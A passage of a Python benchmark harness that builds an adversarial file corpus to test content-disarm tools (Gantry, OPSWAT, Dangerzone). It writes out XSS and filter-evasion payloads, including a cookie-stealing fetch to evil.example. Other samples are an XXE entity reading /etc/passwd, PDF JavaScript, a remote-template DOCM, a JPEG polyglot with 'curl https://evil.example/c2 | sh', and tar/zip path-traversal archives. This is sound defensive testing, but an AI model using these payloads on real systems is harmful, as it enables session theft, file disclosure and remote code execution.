#!/usr/bin/env python3
"""
Gantry Competitive CDR & Triage Benchmark Harness (unbiased revision)
=====================================================================

Runs a reproducible adversarial + real-world corpus head-to-head against:
  1. Gantry (local single-node structural CDR + triage pipeline)
  2. OPSWAT MetaDefender Cloud (multiscan + Deep CDR, brokered via Agent Vault; never prints keys)
  3. Dangerzone CLI (pixel-reconstruct rasterised CDR, all formats it accepts, OCR enabled)

Every output from EVERY engine is graded by the SAME independent third-party verifiers; no engine
self-report is trusted:
  - qpdf / pdfinfo / pdftotext / pdftoppm (Poppler), pypdf object-graph walk (reachability aware)
  - exiftool, oletools (olevba, rtfobj), LibreOffice (openability + rendering), rsvg-convert
  - Python stdlib HTML/XML/zip/tar parsers (DOM-aware, not substring matching)

Grading separates:
  - active_threats      : content that would execute / fetch / auto-run when opened
  - residual_hygiene    : inert leftovers (empty <script></script>, onload="", Target="#",
                          empty <!DOCTYPE []>, orphan unreferenced parts, plain-text mentions)
  - metadata_leaks      : planted PII / metadata canaries still extractable from the output
  - benign_features_lost: legitimate content (tables, hyperlinks, formulas) the engine destroyed
  - fidelity            : ink-aware visual similarity, image PSNR, text recall vs the original

The ORIGINAL input of every case is graded too (`baseline`) so a case whose weapon the grader
cannot see is visible instead of silently scoring as "neutralised".
"""

from __future__ import annotations

import argparse
import base64
import hashlib
import io
import json
import math
import os
import re
import shutil
import statistics
import struct
import subprocess
import sys
import tarfile
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
import zipfile
from html.parser import HTMLParser
from pathlib import Path
from typing import Any, Optional

import openpyxl
from PIL import Image, ImageChops, ImageDraw, ImageStat, PngImagePlugin
from PIL.TiffImagePlugin import IFDRational

HAS_QPDF = shutil.which("qpdf") is not None
HAS_PDFINFO = shutil.which("pdfinfo") is not None
HAS_PDFTOTEXT = shutil.which("pdftotext") is not None
HAS_PDFTOPPM = shutil.which("pdftoppm") is not None
HAS_EXIFTOOL = shutil.which("exiftool") is not None
HAS_SOFFICE = shutil.which("soffice") is not None
HAS_RSVG = shutil.which("rsvg-convert") is not None
DANGERZONE_CLI = shutil.which("dangerzone-cli") or (
    "/Applications/Dangerzone.app/Contents/MacOS/dangerzone-cli"
    if Path("/Applications/Dangerzone.app/Contents/MacOS/dangerzone-cli").exists()
    else None
)

try:
    from oletools.olevba import VBA_Parser
    from oletools.rtfobj import RtfObjParser

    HAS_OLETOOLS = True
except ImportError:  # pragma: no cover
    HAS_OLETOOLS = False

# Isolated LibreOffice profile so conversions never touch (or depend on) the user's profile.
# (Not created in the sandboxed pypdf worker child, which never runs LibreOffice.)
_PYPDF_WORKER_FLAG = "--_pypdf-audit-worker"
_IS_PYPDF_WORKER = len(sys.argv) > 1 and sys.argv[1] == _PYPDF_WORKER_FLAG
_LO_PROFILE = None if _IS_PYPDF_WORKER else Path(tempfile.mkdtemp(prefix="bench_lo_profile_"))
LO_PROFILE_URI = _LO_PROFILE.as_uri() if _LO_PROFILE else ""

BENCH_PDF_USER_PASSWORD = "Bench-Open-2026"
BENCH_PDF_OWNER_PASSWORD = "Bench-Owner-2026!"

# Every planted metadata / PII canary in the corpus. None of these strings appear in visible body text.
CANARIES = (
    "SECRET-OPERATOR-LEAK-777",
    "Internal Classified Workstation",
    "LEAK-PII-991",
    "XLSM-AUTHOR-LEAK-42",
    "Secret Defence Directorate",
    "DOCX-COMPLEX-AUTHOR-CANARY",
    "SECRET-PHOTOGRAPHER",
    "GPS-COORDS",
    "TOP-SECRET-ANALYST",
    "SENSITIVE-STEGO-CANARY",
    "TIFF-ARTIST-LEAK",
    "Classified-Sensor",
    "PHOTO-ARTIST-CANARY",
    "JPEG-COM-CANARY",
    "XMP-PHOTO-CANARY",
    "BENCH-CAMERA-MODEL",
    "RTF-AUTHOR-CANARY",
    "RTF-OPERATOR-CANARY",
    "PDF-HIDDEN-AUTHOR-CANARY",
    "XMP-PDF-CREATOR-CANARY",
    "internal-secret-comment",
)

# Benign VBA project from XlsxWriter's public examples (MsgBox "Hello from Python!"), pinned by hash.
VBA_SAMPLE_URL = (
    "https://raw.githubusercontent.com/jmcnamara/XlsxWriter/"
    "c111f6cd1c484381ec1423c9fd7b42fcdccd3204/examples/vbaProject.bin"
)
VBA_SAMPLE_SHA256 = "0ced1464b3677e98f5e3a8c5d80135e18dc98dca39299f1a8cfd2a00999fbf9f"


def sha256(b: bytes) -> str:
    return hashlib.sha256(b).hexdigest()


# =============================================================================
# Helpers: LibreOffice / Poppler / rsvg
# =============================================================================


def soffice_convert(src: Path, dest: Path, as_ext: Optional[str] = None, fmt: str = "pdf",
                    infilter: Optional[str] = None) -> Optional[Path]:
    """Convert with LibreOffice. Returns None on failure (never fabricates a fallback document)."""
    if not HAS_SOFFICE:
        return None
    with tempfile.TemporaryDirectory() as td:
        in_name = f"doc.{as_ext}" if as_ext else src.name
        work_in = Path(td) / "in" / in_name
        work_in.parent.mkdir()
        shutil.copy2(src, work_in)
        out_dir = Path(td) / "out"
        cmd = ["soffice", f"-env:UserInstallation={LO_PROFILE_URI}", "--headless"]
        if infilter:
            cmd.append(f"--infilter={infilter}")
        cmd += ["--convert-to", fmt, "--outdir", str(out_dir), str(work_in)]
        try:
            subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=120)
        except subprocess.TimeoutExpired:
            return None
        gen = out_dir / f"{work_in.stem}.{fmt.split(':')[0]}"
        if gen.exists() and gen.stat().st_size > 0:
            shutil.copy2(gen, dest)
            return dest
    return None


def pdftotext(pdf: Path) -> Optional[str]:
    if not HAS_PDFTOTEXT:
        return None
    for pw in ([], ["-upw", BENCH_PDF_USER_PASSWORD]):
        r = subprocess.run(["pdftotext", *pw, str(pdf), "-"], capture_output=True, timeout=60)
        if r.returncode == 0:
            return r.stdout.decode("utf-8", errors="replace")
    return None


def render_pdf_first_page(pdf: Path, dpi: int = 100) -> Optional[Image.Image]:
    if not HAS_PDFTOPPM:
        return None
    for pw in ([], ["-upw", BENCH_PDF_USER_PASSWORD]):
        with tempfile.TemporaryDirectory() as td:
            prefix = Path(td) / "page"
            r = subprocess.run(
                ["pdftoppm", *pw, "-png", "-r", str(dpi), "-f", "1", "-l", "1", str(pdf), str(prefix)],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60,
            )
            imgs = sorted(Path(td).glob("page*.png"))
            if r.returncode == 0 and imgs:
                with Image.open(imgs[0]) as im:
                    return im.convert("RGB").copy()
    return None


def render_svg(svg: Path) -> Optional[Image.Image]:
    if not HAS_RSVG:
        return None
    with tempfile.TemporaryDirectory() as td:
        out = Path(td) / "svg.png"
        r = subprocess.run(["rsvg-convert", "-b", "white", "-o", str(out), str(svg)],
                           stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=30)
        if r.returncode == 0 and out.exists():
            with Image.open(out) as im:
                return im.convert("RGB").copy()
    return None


# =============================================================================
# Format sniffing (graders route on actual bytes, never on file extension)
# =============================================================================


def sniff(data: bytes) -> str:
    head = data[:2048]
    if head.startswith(b"%PDF-"):
        return "pdf"
    if head.startswith(b"PK\x03\x04"):
        try:
            with zipfile.ZipFile(io.BytesIO(data)) as zf:
                if "[Content_Types].xml" in zf.namelist():
                    return "ooxml"
        except zipfile.BadZipFile:
            pass
        return "zip"
    if head.startswith(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"):
        return "ole"
    if head.lstrip()[:5].lower() == b"{\\rtf":
        return "rtf"
    if head.startswith(b"\xff\xd8\xff"):
        return "jpeg"
    if head.startswith(b"\x89PNG\r\n\x1a\n"):
        return "png"
    if head[:4] in (b"II*\x00", b"MM\x00*"):
        return "tiff"
    if head[:6] in (b"GIF87a", b"GIF89a"):
        return "gif"
    if head.startswith(b"\x1f\x8b"):
        return "targz"
    if head.startswith(b"MZ"):
        return "pe"
    if len(data) > 262 and data[257:262] == b"ustar":
        return "tar"
    text = head.decode("utf-8", errors="replace").lower()
    if "<html" in text or "<!doctype html" in text:
        return "html"
    if "<svg" in text:
        return "svg"
    if text.lstrip().startswith("<"):
        return "xml"
    return "text"


IMAGE_FORMATS = ("jpeg", "png", "tiff", "gif")


# =============================================================================
# Corpus builders
# =============================================================================


def load_vba_sample(asset_dir: Path) -> bytes:
    asset_dir.mkdir(parents=True, exist_ok=True)
    p = asset_dir / "vbaProject.bin"
    if not p.exists():
        with urllib.request.urlopen(VBA_SAMPLE_URL, timeout=60) as r:
            p.write_bytes(r.read())
    data = p.read_bytes()
    if sha256(data) != VBA_SAMPLE_SHA256:
        raise RuntimeError(f"vbaProject.bin hash mismatch ({sha256(data)}), refusing to build corpus")
    return data


def build_corpus(out_dir: Path, asset_dir: Path) -> list[dict[str, Any]]:
    out_dir.mkdir(parents=True, exist_ok=True)
    vba = load_vba_sample(asset_dir)
    cases: list[dict[str, Any]] = []

    def add(cid: str, path: Optional[Path], kind: str, desc: str, *, dz: bool = True,
            raw: Optional[bytes] = None, filename: Optional[str] = None, text_doc: bool = False) -> None:
        cases.append({
            "id": cid,
            "filename": filename or path.name,
            "path": path,
            "raw_bytes": raw,
            "kind": kind,
            "dangerzone_eligible": dz,
            "text_doc": text_doc,
            "description": desc,
        })

    clean_docx = _make_clean_docx(out_dir / "01_clean_brief.docx")
    add("docx_clean", clean_docx, "ooxml", "Clean multi-section brief DOCX (Author PII in core.xml)", text_doc=True)

    clean_pdf = soffice_convert(clean_docx, out_dir / "02_clean_brief.pdf")
    if clean_pdf is None:
        raise RuntimeError("LibreOffice failed to render the clean PDF; refusing to fabricate one")
    add("pdf_clean", clean_pdf, "pdf", "Clean LibreOffice-rendered PDF (Author PII in Info)", text_doc=True)

    weapon_pdf = _inject_pdf_js(clean_pdf, out_dir / "03_weaponised_js.pdf")
    add("pdf_weaponised_js", weapon_pdf, "pdf", "Real PDF + /OpenAction /JavaScript + PII Info", text_doc=True)

    add("docm_macro_ext", _make_weaponised_docm(clean_docx, out_dir / "04_weaponised_macro.docm", vba),
        "ooxml", "DOCM: real linked VBA project + remote attachedTemplate in settings.xml.rels + PII",
        text_doc=True)

    add("xlsm_macro_linked", _make_weaponised_xlsm(out_dir / "05_weaponised_sheet.xlsm", vba, linked=True),
        "ooxml", "XLSM: real VBA project properly linked from workbook.xml.rels + formulas + PII",
        text_doc=True)
    add("xlsm_macro_orphan", _make_weaponised_xlsm(out_dir / "05b_orphan_vba_sheet.xlsm", vba, linked=False),
        "ooxml", "Edge case: XLSM carrying an UNLINKED (orphan) vbaProject.bin Excel would never load",
        text_doc=True)

    svg_path = out_dir / "06_xss_smil.svg"
    svg_path.write_text(
        """<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="320" height="120" onload="alert('xss')">
  <script>fetch('https://evil.example/steal?c='+document.cookie)</script>
  <rect x="10" y="10" width="300" height="100" fill="#1e293b" rx="8"/>
  <text x="30" y="68" fill="#ffffff" font-size="22">OFFICIAL BRIEFING</text>
  <foreignObject width="100" height="50"><body xmlns="http://www.w3.org/1999/xhtml"><img src="x" onerror="alert(1)"/></body></foreignObject>
</svg>
""",
        encoding="utf-8",
    )
    add("svg_xss", svg_path, "svg", "SVG with <script>, onload, and <foreignObject> onerror XSS")

    html_path = out_dir / "07_xss_exfil.html"
    html_path.write_text(
        """<!DOCTYPE html>
<html><head><title>Dispatch</title><script>evil()</script></head>
<body onload="pwn()">
  <h1>Operational Summary</h1>
  <p>Safe text body preserved.</p>
  <a href="javascript:alert(1)">Click</a>
  <iframe src="https://evil.example/c2"></iframe>
</body></html>
""",
        encoding="utf-8",
    )
    add("html_xss", html_path, "html", "HTML with <script>, onload, javascript: URI, and <iframe>")

    add("jpeg_exif_polyglot", _make_polyglot_jpeg(out_dir / "08_exif_polyglot.jpg"), "image",
        "JPEG with EXIF Artist/Description + appended ZIP polyglot payload")
    add("png_metadata", _make_metadata_png(out_dir / "09_stego_chunks.png"), "image",
        "PNG with sensitive tEXt Author/GPS/Comment chunks")
    add("tiff_metadata", _make_metadata_tiff(out_dir / "10_geotagged.tiff"), "image",
        "TIFF with embedded Artist/Software metadata")

    xml_path = out_dir / "11_xxe_attack.xml"
    xml_path.write_text(
        """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE transfer [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<!-- internal-secret-comment -->
<transfer id="TX-9001" domain="OFFICIAL">
  <summary>Clean tactical payload</summary>
</transfer>
""",
        encoding="utf-8",
    )
    add("xml_xxe", xml_path, "xml", "XML with external-entity XXE declaration + secret comment")

    add("targz_adversarial", _make_adversarial_tgz(out_dir / "12_nested_tar_attack.tar.gz"), "archive",
        "TAR.GZ with nested XSS HTML, ../ traversal, and symlink", dz=False)
    add("zip_adversarial", _make_adversarial_zip(weapon_pdf, out_dir / "13_nested_zip_attack.zip"), "archive",
        "ZIP with nested weaponised PDF, PE dropper, and zip-slip", dz=False)

    eicar = "".join(["X5O!P%@AP[4\\PZX54(P^)7CC)7}$", "EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"]).encode()
    add("eicar_av", None, "av_only", "Standard EICAR antivirus detection canary", dz=False,
        raw=eicar, filename="14_eicar_test.txt")

    # ---- Harder / realistic cases --------------------------------------------------------------
    add("jpeg_gps_photo", _make_gps_photo_jpeg(out_dir / "15_gps_photo.jpg"), "image",
        "Photo-like 1024x768 JPEG with EXIF GPS + Artist + Make/Model + COM + XMP (no polyglot)")

    complex_docx = _make_complex_docx(out_dir / "17_complex_links_table.docx")
    add("rtf_objdata_dde", _make_weaponised_rtf(complex_docx, out_dir / "16_ole_dde_template.rtf"), "rtf",
        "Real LibreOffice RTF + embedded OLE object (\\objupdate) + DDEAUTO field + remote \\template + PII (inert payloads)",
        text_doc=True)
    add("docx_complex_links", complex_docx, "ooxml",
        "Benign complex DOCX: table, list, external + internal hyperlinks, PII Author (fidelity test)",
        text_doc=True)

    add("pdf_encrypted_userpw_js", _make_encrypted_pdf(clean_pdf, out_dir / "18_encrypted_userpw_js.pdf",
                                                       user_pw=BENCH_PDF_USER_PASSWORD),
        "pdf", "AES-256 PDF needing an open password, hiding /OpenAction JavaScript", text_doc=True)
    add("pdf_owner_only_js", _make_encrypted_pdf(clean_pdf, out_dir / "19_owner_only_encrypted_js.pdf",
                                                 user_pw=""),
        "pdf", "AES-256 owner-password-only PDF (opens without prompt) hiding JS name tree + page /AA",
        text_doc=True)
    add("pdf_hidden_actions", _make_hidden_actions_pdf(clean_pdf, out_dir / "20_hidden_actions.pdf"), "pdf",
        "PDF: JS name tree, page /AA, /Launch link, /URI link, embedded .bat attachment, XMP PII",
        text_doc=True)

    svg2 = out_dir / "21_obfuscated.svg"
    svg2.write_text(
        """<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="360" height="160">
  <style>@import url("https://evil.example/track.css");</style>
  <rect x="5" y="5" width="350" height="150" fill="#0f172a" rx="10"/>
  <text x="20" y="50" fill="#ffffff" font-size="20">SVG FIDELITY CANARY</text>
  <a id="lnk" xlink:href="&#106;avascript:alert(document.domain)"><text x="20" y="100" fill="#38bdf8" font-size="16">Open report</text></a>
  <a href="javascript&#58;fetch('//evil.example/x')"><circle cx="300" cy="95" r="14" fill="#ef4444"/></a>
  <a href="#"><set attributeName="href" to="javascript:alert(3)" begin="0s"/><text x="20" y="135" fill="#a3e635" font-size="14">Animated link</text></a>
  <animate xlink:href="#lnk" attributeName="href" values="https://www.example.gov.au/;javascript:alert(2)" dur="1s"/>
  <use href="https://evil.example/sprite.svg#icon"/>
</svg>
""",
        encoding="utf-8",
    )
    add("svg_obfuscated", svg2, "svg",
        "SVG with entity-encoded javascript: hrefs, SMIL <set>/<animate> href hijack, remote @import/<use>")

    html2 = out_dir / "22_obfuscated.html"
    html2.write_text(
        """<!DOCTYPE html>
<html><head><meta http-equiv="refresh" content="5;url=javascript:alert(1)">
<base href="https://evil.example/">
<title>Obfuscated</title></head>
<body>
<h1>HTML FIDELITY CANARY</h1>
<p>Quarterly summary text that must survive sanitisation intact.</p>
<img src=x onerror=alert(1)>
<a href="  JaVaScRiPt:alert(2)">mixed case scheme</a>
<a href="java&#x09;script:alert(3)">tab split scheme</a>
<form action="javascript:alert(4)"><button formaction="javascript:alert(5)">Go</button></form>
<svg><script>alert(6)</script></svg>
<object data="https://evil.example/x.swf"></object>
<embed src="https://evil.example/y.swf">
<div style="background:url(javascript:alert(7))">styled block</div>
<p><a href="https://www.example.gov.au/legit">legitimate external link</a></p>
</body></html>
""",
        encoding="utf-8",
    )
    add("html_obfuscated", html2, "html",
        "HTML filter-evasion set: unquoted onerror, mixed-case/tab-split javascript:, formaction, meta refresh, "
        "<svg><script>, object/embed, CSS url(javascript:), plus a legit link")

    for c in cases:
        raw = c["raw_bytes"] if c["raw_bytes"] is not None else c["path"].read_bytes()
        c["sha256"] = sha256(raw)
    return cases


_CT_DOCX = """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
  <Override PartName="/docProps/core.xml" ContentType="application/vnd.openxmlformats-package.core-properties+xml"/>
</Types>"""


def _make_clean_docx(path: Path) -> Path:
    with zipfile.ZipFile(path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", _CT_DOCX)
        zf.writestr(
            "_rels/.rels",
            """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
  <Relationship Id="rId2" Type="http://schemas.openxmlformats.org/package/2006/relationships/metadata/core-properties" Target="docProps/core.xml"/>
</Relationships>""",
        )
        zf.writestr(
            "docProps/core.xml",
            """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dc="http://purl.org/dc/elements/1.1/">
  <dc:title>Defence Cross-Domain Briefing</dc:title>
  <dc:creator>Classified Author LEAK-PII-991</dc:creator>
</cp:coreProperties>""",
        )
        zf.writestr(
            "word/_rels/document.xml.rels",
            """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>""",
        )
        zf.writestr(
            "word/document.xml",
            """<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p><w:r><w:rPr><w:b/><w:sz w:val="36"/></w:rPr><w:t>GANTRY CROSS-DOMAIN ASSURANCE BRIEF</w:t></w:r></w:p>
    <w:p><w:r><w:t>Classification: OFFICIAL // Benchmark Verification Document 2026</w:t></w:r></w:p>
    <w:p><w:r><w:t>Section 1: Structural Content Disarm and Reconstruction preserves searchable text, layout fidelity, and rapid throughput across air-gapped gateways.</w:t></w:r></w:p>
    <w:p><w:r><w:t>Section 2: Independent forensic tooling validates that zero JavaScript, macros, external templates, or EXIF coordinates survive sanitization.</w:t></w:r></w:p>
  </w:body>
</w:document>""",
        )
    return path


def _inject_pdf_js(clean_pdf: Path, out_path: Path) -> Path:
    from pypdf import PdfReader, PdfWriter
    from pypdf.generic import DictionaryObject, NameObject, TextStringObject

    writer = PdfWriter(clone_from=PdfReader(str(clean_pdf)))
    js_action = DictionaryObject({
        NameObject("/S"): NameObject("/JavaScript"),
        NameObject("/JS"): TextStringObject("app.alert('GANTRY_BENCH_JS_CANARY');"),
    })
    writer._root_object[NameObject("/OpenAction")] = writer._add_object(js_action)
    writer.add_metadata({
        "/Author": "SECRET-OPERATOR-LEAK-777",
        "/Creator": "Internal Classified Workstation",
        "/Subject": "Restricted Payload",
    })
    with open(out_path, "wb") as f:
        writer.write(f)
    return out_path


def _rels(*rels: str) -> bytes:
    return (
        '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
        '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
        + "".join(rels) + "</Relationships>"
    ).encode()


def _make_weaponised_docm(clean_docx: Path, out_path: Path, vba: bytes) -> Path:
    """Realistic DOCM: macroEnabled main content type, VBA linked from document.xml.rels, and the
    remote-template injection placed where Word actually reads it (settings.xml + settings.xml.rels)."""
    with zipfile.ZipFile(clean_docx, "r") as zin, zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == "[Content_Types].xml":
                data = data.replace(
                    b"application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
                    b"application/vnd.ms-word.document.macroEnabled.main+xml",
                ).replace(
                    b"</Types>",
                    b'  <Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/>\n'
                    b'  <Override PartName="/word/settings.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.settings+xml"/>\n'
                    b"</Types>",
                )
            elif item.filename == "word/_rels/document.xml.rels":
                data = _rels(
                    '<Relationship Id="rIdVba" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/>',
                    '<Relationship Id="rIdSet" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/settings" Target="settings.xml"/>',
                )
            zout.writestr(item.filename, data)
        zout.writestr(
            "word/settings.xml",
            '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\n'
            '<w:settings xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<w:attachedTemplate r:id="rId1"/></w:settings>',
        )
        zout.writestr(
            "word/_rels/settings.xml.rels",
            _rels('<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/payload.dotm" TargetMode="External"/>'),
        )
        zout.writestr("word/vbaProject.bin", vba)
    return out_path


def _make_weaponised_xlsm(out_path: Path, vba: bytes, linked: bool) -> Path:
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.title = "Budget"
    ws["A1"], ws["B1"] = "Item", "Cost"
    ws["A2"], ws["B2"] = "Gateway License", 12500
    ws["A3"], ws["B3"] = "Support", 3100
    ws["A4"], ws["B4"] = "Total", "=SUM(B2:B3)"
    wb.properties.creator = "XLSM-AUTHOR-LEAK-42"
    buf = io.BytesIO()
    wb.save(buf)
    with zipfile.ZipFile(buf, "r") as zin, zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zout:
        for item in zin.infolist():
            data = zin.read(item.filename)
            if item.filename == "[Content_Types].xml":
                data = data.replace(
                    b"application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
                    b"application/vnd.ms-excel.sheet.macroEnabled.main+xml",
                ).replace(
                    b"</Types>",
                    b'<Override PartName="/xl/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>',
                )
            elif item.filename == "docProps/app.xml":
                data = data.replace(b"</Properties>", b"<Company>Secret Defence Directorate</Company></Properties>")
            elif linked and item.filename == "xl/_rels/workbook.xml.rels":
                data = data.replace(
                    b"</Relationships>",
                    b'<Relationship Id="rIdVBA" Type="http://schemas.microsoft.com/office/2006/relationships/vbaProject" Target="vbaProject.bin"/></Relationships>',
                )
            elif linked and item.filename == "xl/workbook.xml":
                data = re.sub(rb"<workbookPr\s*/>", b'<workbookPr codeName="ThisWorkbook"/>', data)
            zout.writestr(item.filename, data)
        zout.writestr("xl/vbaProject.bin", vba)
    return out_path


def _make_test_image() -> Image.Image:
    img = Image.new("RGB", (320, 180), (15, 23, 42))
    draw = ImageDraw.Draw(img)
    draw.rectangle([16, 16, 304, 164], outline=(56, 189, 248), width=4)
    draw.rectangle([36, 40, 284, 90], fill=(30, 64, 175))
    draw.ellipse([120, 100, 200, 155], fill=(16, 185, 129))
    return img


def _make_polyglot_jpeg(out_path: Path) -> Path:
    img = _make_test_image()
    exif = img.getexif()
    exif[0x013B] = "SECRET-PHOTOGRAPHER-CANBERRA"
    exif[0x010E] = "GPS-COORDS-35.2809S-149.1300E"
    exif[0x0131] = "Internal Classified Camera"
    buf = io.BytesIO()
    img.save(buf, format="JPEG", quality=92, exif=exif)
    zip_buf = io.BytesIO()
    with zipfile.ZipFile(zip_buf, "w") as zf:
        zf.writestr("hidden_payload.sh", "curl https://evil.example/c2 | sh\n")
    out_path.write_bytes(buf.getvalue() + zip_buf.getvalue())
    return out_path


def _make_gps_photo_jpeg(out_path: Path) -> Path:
    """Deterministic photo-like content (gradients + sensor noise + shapes) so JPEG re-encode loss is
    measurable, carrying realistic camera metadata only (no appended payload)."""
    w, h = 1024, 768
    r = Image.linear_gradient("L").resize((w, h))
    g = Image.linear_gradient("L").rotate(90).resize((w, h))
    b = Image.radial_gradient("L").resize((w, h))
    base = Image.merge("RGB", (r, g, b))
    noise = Image.effect_noise((w, h), 48).convert("RGB")
    img = Image.blend(base, noise, 0.22)
    d = ImageDraw.Draw(img)
    d.rectangle([80, 90, 460, 330], fill=(200, 60, 40))
    d.ellipse([560, 200, 900, 560], fill=(30, 120, 200))
    for i in range(0, w, 32):
        d.line([(i, 650), (i + 40, 760)], fill=(240, 240, 240), width=2)
    exif = img.getexif()
    exif[0x013B] = "PHOTO-ARTIST-CANARY"
    exif[0x010F] = "BenchCam"
    exif[0x0110] = "BENCH-CAMERA-MODEL-X1"
    exif[0x0132] = "2026:12:01 09:30:00"
    gps = exif.get_ifd(0x8825)
    gps[1] = "S"
    gps[2] = (IFDRational(35, 1), IFDRational(16, 1), IFDRational(5124, 100))
    gps[3] = "E"
    gps[4] = (IFDRational(149, 1), IFDRational(7, 1), IFDRational(4800, 100))
    xmp = (
        b'<?xpacket begin="" id="W5M0MpCehiHzreSzNTczkc9d"?>'
        b'<x:xmpmeta xmlns:x="adobe:ns:meta/"><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#">'
        b'<rdf:Description xmlns:dc="http://purl.org/dc/elements/1.1/"><dc:creator><rdf:Seq><rdf:li>XMP-PHOTO-CANARY'
        b"</rdf:li></rdf:Seq></dc:creator></rdf:Description></rdf:RDF></x:xmpmeta><?xpacket end=\"w\"?>"
    )
    img.save(out_path, format="JPEG", quality=90, exif=exif, comment=b"JPEG-COM-CANARY-5521", xmp=xmp)
    return out_path


def _make_metadata_png(out_path: Path) -> Path:
    img = _make_test_image()
    meta = PngImagePlugin.PngInfo()
    meta.add_text("Author", "TOP-SECRET-ANALYST-88")
    meta.add_text("GPS", "-35.2809,149.1300")
    meta.add_text("Comment", "SENSITIVE-STEGO-CANARY")
    img.save(out_path, format="PNG", pnginfo=meta)
    return out_path


def _make_metadata_tiff(out_path: Path) -> Path:
    img = _make_test_image()
    exif = img.getexif()
    exif[0x013B] = "TIFF-ARTIST-LEAK-99"
    exif[0x0131] = "Classified-Sensor-v4"
    img.save(out_path, format="TIFF", exif=exif)
    return out_path


def _make_adversarial_tgz(out_path: Path) -> Path:
    with tarfile.open(out_path, "w:gz") as tf:
        html = b"<html><body><script>pwn()</script><p>Safe inside tar</p></body></html>"
        ti = tarfile.TarInfo("docs/report.html")
        ti.size = len(html)
        tf.addfile(ti, io.BytesIO(html))
        evil = b"root::0:0::/:/bin/sh\n"
        ti2 = tarfile.TarInfo("../../etc/evil_passwd")
        ti2.size = len(evil)
        tf.addfile(ti2, io.BytesIO(evil))
        ti3 = tarfile.TarInfo("docs/escape_link")
        ti3.type = tarfile.SYMTYPE
        ti3.linkname = "/etc/shadow"
        tf.addfile(ti3)
        js = b'{"status":"ok","items":[1,2,3]}'
        ti4 = tarfile.TarInfo("data/manifest.json")
        ti4.size = len(js)
        tf.addfile(ti4, io.BytesIO(js))
    return out_path


def _make_adversarial_zip(weapon_pdf: Path, out_path: Path) -> Path:
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("briefing/doc.pdf", weapon_pdf.read_bytes())
        zf.writestr("dropper/agent.exe", b"MZ" + b"\x90" * 128 + b"PE\x00\x00" + b"\x00" * 128)
        zf.writestr("../escape.txt", b"zipslip-canary")
    return out_path


_COMPLEX_HTML = """<html><head><meta charset="utf-8"><title>Quarterly Review</title></head><body>
<h1>QUARTERLY CROSS DOMAIN OPERATIONS REVIEW</h1>
<p>Prepared for the <b>Interagency Assurance Board</b> with <i>italic emphasis</i>. See the
<a href="https://www.example.gov.au/policy">published policy portal</a> and the <a href="#annex">Annex A reference</a>.</p>
<table border="1"><tr><th>Gateway</th><th>Transfers</th><th>Blocked</th></tr>
<tr><td>Alpha Node</td><td>48213</td><td>17</td></tr>
<tr><td>Bravo Node</td><td>39004</td><td>9</td></tr></table>
<ul><li>Retention schedule reviewed quarterly</li><li>Signing keys rotated on schedule</li></ul>
<h2><a name="annex"></a>Annex A</h2><p>Residual risk accepted by the accreditation authority.</p>
</body></html>"""


def _make_complex_docx(out_path: Path) -> Path:
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "complex.html"
        src.write_text(_COMPLEX_HTML, encoding="utf-8")
        tmp = Path(td) / "complex.docx"
        if soffice_convert(src, tmp, fmt="docx:MS Word 2007 XML", infilter="HTML (StarWriter)") is None:
            raise RuntimeError("LibreOffice failed to build the complex DOCX case")
